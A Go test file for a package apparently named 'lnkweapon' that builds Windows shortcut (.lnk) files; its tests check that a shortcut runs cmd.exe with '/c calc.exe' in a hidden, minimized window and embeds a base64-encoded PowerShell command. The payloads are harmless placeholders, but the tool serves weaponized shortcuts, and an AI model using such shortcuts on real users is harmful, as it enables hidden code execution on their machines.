package lnkweapon

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"unicode/utf16"

	"testing"
)

func TestGenerateHeader(t *testing.T) {
	b, err := Generate(Options{Target: `C:\Windows\System32\cmd.exe`, Args: "/c calc.exe", Hidden: true})
	if err != nil {
		t.Fatal(err)
	}
	if len(b) < 76 {
		t.Fatalf("too short: %d", len(b))
	}
	if got := binary.LittleEndian.Uint32(b[0:4]); got != 0x4C {
		t.Fatalf("HeaderSize = %#x, want 0x4C", got)
	}
	if !bytes.Equal(b[4:20], linkCLSID) {
		t.Fatalf("bad LinkCLSID")
	}
	flags := binary.LittleEndian.Uint32(b[20:24])
	for _, f := range []uint32{flagHasLinkInfo, flagHasArguments, flagHasIconLoc, flagIsUnicode} {
		if flags&f == 0 {
			t.Fatalf("missing flag %#x in %#x", f, flags)
		}
	}
	// ShowCommand at offset 60 must be SW_SHOWMINNOACTIVE when Hidden.
	if got := binary.LittleEndian.Uint32(b[60:64]); got != swShowMinNoActive {
		t.Fatalf("ShowCommand = %d, want %d", got, swShowMinNoActive)
	}
	// The arguments must appear as a UTF-16LE run somewhere in the file.
	if !containsUTF16(b, "/c calc.exe") {
		t.Fatalf("arguments not found as UTF-16LE")
	}
	if !bytes.Contains(b, append([]byte(`C:\Windows\System32\cmd.exe`), 0x00)) {
		t.Fatalf("LocalBasePath (ANSI) not found")
	}
}

func TestPSCommandEncoded(t *testing.T) {
	o := Options{PSCommand: "whoami", Encode: true}
	b, err := Generate(o)
	if err != nil {
		t.Fatal(err)
	}
	// Target must have become powershell (LocalBasePath, ANSI) and -EncodedCommand
	// must carry b64(UTF-16LE("whoami")).
	if !bytes.Contains(b, append([]byte(defaultPS), 0x00)) {
		t.Fatalf("powershell LocalBasePath not embedded")
	}
	want := base64.StdEncoding.EncodeToString(utf16le("whoami"))
	if !containsUTF16(b, "-EncodedCommand "+want) {
		t.Fatalf("encoded command %q not embedded", want)
	}
}

func utf16le(s string) []byte {
	u := utf16.Encode([]rune(s))
	out := make([]byte, len(u)*2)
	for i, r := range u {
		binary.LittleEndian.PutUint16(out[i*2:], r)
	}
	return out
}

func containsUTF16(hay []byte, s string) bool {
	return bytes.Contains(hay, utf16le(s))
}
